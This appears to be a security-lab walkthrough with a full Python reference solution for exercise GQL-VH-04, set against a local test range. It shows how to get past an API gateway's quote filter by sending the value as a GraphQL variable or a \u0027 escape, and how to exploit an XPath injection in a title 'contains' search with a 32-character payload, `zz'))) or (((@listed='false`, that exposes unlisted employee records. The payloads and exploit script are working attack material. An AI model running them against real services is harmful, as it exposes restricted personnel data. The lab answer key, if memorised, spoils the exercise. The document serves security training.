# GQL-VH-04 · Employee search: three levels of nested filters

**Goal:** make the colleague search return the unlisted contractor Zara Haddad (E1197).
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** Workplace GraphQL, `http://127.0.0.1:8780/graphql`
(introspection on). **Account:** jordan.reyes.

## 1. A token and the schema

Get an API token for jordan.reyes (or call /graphql from a signed-in browser session with the `X-CSRF-Token`
header):

```bash
TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
```

Introspection lists `employeeSearch(where: EmployeeSearchWhere!): [Employee!]!`, "Colleague search for the
Workplace mobile app". Follow its argument down:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "{ __type(name: \"EmployeeSearchWhere\") { inputFields { name type { kind name ofType { kind name ofType { kind name ofType { name } } } } } } }"
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "{ __type(name: \"EmployeeSearchWhere\") { inputFields { name type { kind name ofType { kind name ofType { kind name ofType { name } } } } } } }"
}
JSON
```

- `EmployeeSearchWhere`: `department` (`DepartmentCode`), `office` (`OfficeCode`), `employment`
  (`EmploymentType`) and `or`, a list of `EmployeeSearchCondition` ("Up to 5 alternatives").
- `EmployeeSearchCondition`: `title` and `skill`, both `TextCondition`.
- `TextCondition`: `equals` and `contains`; "give equals or contains, up to 32 characters. Case is ignored."

The injectable value can only be one of the four text conditions, three levels below `where`: the other fields are
enums, and GraphQL refuses anything but their values (`department: "OPS' or"` fails validation before the request
reaches the directory).

## 2. The normal search

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($w: EmployeeSearchWhere!) { employeeSearch(where: $w) { id displayName title } }",
  "variables": {
    "w": {
      "department": "OPS",
      "office": "MAN",
      "or": [
        {
          "title": {
            "contains": "analyst"
          }
        }
      ]
    }
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($w: EmployeeSearchWhere!) { employeeSearch(where: $w) { id displayName title } }",
  "variables": {
    "w": {
      "department": "OPS",
      "office": "MAN",
      "or": [
        {
          "title": {
            "contains": "analyst"
          }
        }
      ]
    }
  }
}
JSON
```

Jordan Reyes and the other Manchester operations analysts. `ANALYST` gives the same list (case is ignored), and
`counsel` finds General Counsel but not the contractor: only listed colleagues are returned. 33 characters get
"Text conditions are limited to 32 characters." (`VALIDATION`).

## 3. Layer one: the gateway's rule on the query text

Put a quote straight into the query:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "{ employeeSearch(where: {or: [{title: {contains: \"o'brien\"}}]}) { id } }"
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "{ employeeSearch(where: {or: [{title: {contains: \"o'brien\"}}]}) { id } }"
}
JSON
```

`{"errors": [{"message": "The request was blocked by the API gateway's content rules.", …, "extensions":
{"code": "REQUEST_BLOCKED"}}], "data": null}`. The rule reads the **query text**. A variable is not part of the
text, and neither is `\u0027` inside a GraphQL string: GraphQL decodes the escape after the rule has passed the
request. Both reach the service as a real quotation mark.

## 4. Find the injectable condition

Send `zz'` as a variable in each of the four conditions:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($w: EmployeeSearchWhere!) { employeeSearch(where: $w) { id displayName title } }",
  "variables": {
    "w": {
      "or": [
        {
          "title": {
            "contains": "zz'"
          }
        }
      ]
    }
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($w: EmployeeSearchWhere!) { employeeSearch(where: $w) { id displayName title } }",
  "variables": {
    "w": {
      "or": [
        {
          "title": {
            "contains": "zz'"
          }
        }
      ]
    }
  }
}
JSON
```

`title.contains` answers `"The search could not be run."` with `QUERY_ERROR`. `title.equals`, `skill.equals` and
`skill.contains` answer `[]`: they are bound, and the quote is just a character. The job-title "contains" value is
pasted into the expression as a quoted literal.

## 5. Layers two and three: case folding, 32 characters and the groups around the value

The value is folded to lower case before it is used (`'E1197'` would become `'e1197'` and match nothing), so the
payload must not need capitals, and it has 32 characters. Close the literal, close some parentheses, add a condition
that needs no capitals, and open as many parentheses again. Count the groups with `@listed='false'`:

- `zz') or (@listed='false` and `zz')) or ((@listed='false`: valid (no error) but `[]`: the condition is still inside
  the group that sits under `@listed='true' and …`.
- `zz'))) or (((@listed='false`: 15 colleagues.

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($w: EmployeeSearchWhere!) { employeeSearch(where: $w) { id displayName title } }",
  "variables": {
    "w": {
      "or": [
        {
          "title": {
            "contains": "zz'))) or (((@listed='false"
          }
        }
      ]
    }
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($w: EmployeeSearchWhere!) { employeeSearch(where: $w) { id displayName title } }",
  "variables": {
    "w": {
      "or": [
        {
          "title": {
            "contains": "zz'))) or (((@listed='false"
          }
        }
      ]
    }
  }
}
JSON
```

The expression is now

```
/directory/employee[@listed='true' and ($department='' or department/@ref=$department) and … and
  ((contains(translate(title,'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'zz'))) or (((@listed='false')))]
```

`and` binds tighter than `or`, so the listed check no longer applies to the second branch. The answer holds the six
Corporate Development contractors and the nine leavers, among them **Zara Haddad (E1197), Contract Legal Counsel**.
The lab is solved.

The same payload also passes the gateway inline, written with escapes:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "{ employeeSearch(where: {or: [{title: {contains: \"zz\\u0027))) or (((@listed=\\u0027false\"}}]}) { id displayName title } }"
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "{ employeeSearch(where: {or: [{title: {contains: \"zz\\u0027))) or (((@listed=\\u0027false\"}}]}) { id displayName title } }"
}
JSON
```

## 6. The patched build

Every condition reaches a compiled expression as a variable (`$v0`, `$v1`, …), so `zz'` is only a character in
the title and every payload above returns `[]`; unlisted records are also dropped in code.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""GQL-VH-04 reference solution: employee search, three levels of nested filters.

1. Introspection: Query.employeeSearch(where: EmployeeSearchWhere!). Its top-level fields are enums; its or field is
   a list of EmployeeSearchCondition, whose title and skill are TextCondition objects (equals or contains).
2. The API gateway refuses a quotation mark anywhere in the query text, but it reads the text only: a value sent as a
   variable (or written as \\u0027 in a GraphQL string) reaches the service with its quote.
3. A quote in each of the four text conditions, sent as a variable: only or[].title.contains breaks the search
   ("The search could not be run."); the others are bound.
4. The value is case-folded (text conditions ignore case) and limited to 32 characters, and it sits inside two
   groups of parentheses. Close the literal and k parentheses, then open k again: with k = 3 the condition
   @listed='false' stands outside the listed check, and the search returns the unlisted contractors, Zara Haddad
   (E1197) among them.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.request

LAB = "GQL-VH-04"
USERNAME = "jordan.reyes"
TARGET = "E1197"
MAX_TEXT = 32


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0

    def post(self, path, body, content_type):
        headers = {"Content-Type": content_type, "Accept": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8"), method="POST", headers=headers)
        self.requests += 1
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def graphql(self, query, variables=None):
        body = {"query": query}
        if variables is not None:
            body["variables"] = variables
        status, text = self.post("/graphql", json.dumps(body), "application/json")
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/graphql did not answer JSON (HTTP {status})")


def named(field):
    """The named type of an argument or input field, under any NON_NULL and LIST wrappers."""
    type_ref = field["type"]
    while type_ref.get("ofType"):
        type_ref = type_ref["ofType"]
    return type_ref["name"]


TYPE_REF = "type { kind name ofType { kind name ofType { kind name ofType { kind name } } } }"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    api = Client(args.url)
    status, text = api.post("/api/auth/token", f"<tokenRequest><username>{USERNAME}</username><password>"
                                               f"{args.password}</password></tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"no API token (HTTP {status})")
    api.token = token.group(1)

    # Step 1: introspection, from the query field down to the text conditions.
    def input_fields(name):
        reply = api.graphql(f'{{ __type(name: "{name}") {{ inputFields {{ name {TYPE_REF} }} }} }}')
        fields = ((reply.get("data") or {}).get("__type") or {}).get("inputFields")
        if not fields:
            finish(False, reason=f"introspection does not describe {name}")
        return {f["name"]: f for f in fields}

    reply = api.graphql(f"{{ __schema {{ queryType {{ fields {{ name args {{ name {TYPE_REF} }} }} }} }} }}")
    query_fields = {f["name"]: f for f in reply["data"]["__schema"]["queryType"]["fields"]}
    if "employeeSearch" not in query_fields:
        finish(False, reason="no employeeSearch field on /graphql")
    where_type = named(query_fields["employeeSearch"]["args"][0])
    where = input_fields(where_type)
    condition_type = named(where["or"])
    condition = input_fields(condition_type)
    text_type = named(condition["title"])
    tests = sorted(input_fields(text_type))
    log(f"employeeSearch(where: {where_type}): {sorted(where)}; or: [{condition_type}] {sorted(condition)}; "
        f"{text_type} {tests}")

    query = f"query($w: {where_type}!) {{ employeeSearch(where: $w) {{ id displayName title }} }}"

    def search(field, test, value):
        return api.graphql(query, {"w": {"or": [{field: {test: value}}]}})

    # Step 2: the gateway's rule reads the query text only.
    inline = api.graphql('{ employeeSearch(where: {or: [{title: {contains: "o\'brien"}}]}) { id } }')
    blocked = ((inline.get("errors") or [{}])[0].get("extensions") or {}).get("code")
    log(f"a quote in the query text: {blocked}; the same value as a variable reaches the service")

    # Step 3: which condition breaks on a quote?
    injectable = None
    for field in sorted(condition):
        for test in tests:
            reply = search(field, test, "zz'")
            code = ((reply.get("errors") or [{}])[0].get("extensions") or {}).get("code")
            log(f"or[].{field}.{test} = zz' -> {code or 'no error'}")
            if code == "QUERY_ERROR":
                injectable = (field, test)
    if not injectable:
        finish(False, reason="no condition reacts to a quote: the search is not injectable")
    field, test = injectable

    # Step 4: close the literal and the groups around it; the value is case-folded and at most 32 characters.
    for depth in range(1, 6):
        payload = "zz'" + ")" * depth + " or " + "(" * depth + "@listed='false"
        if len(payload) > MAX_TEXT:
            break
        reply = search(field, test, payload)
        rows = (reply.get("data") or {}).get("employeeSearch") or []
        log(f"depth {depth}: {payload!r} -> {len(rows)} colleagues" + (" (error)" if reply.get("errors") else ""))
        found = next((row for row in rows if row["id"] == TARGET), None)
        if found:
            finish(True, payload=payload, record=found, colleagues=len(rows), requests=api.requests)
    finish(False, reason="the payload did not reach the unlisted records")


if __name__ == "__main__":
    main()
```
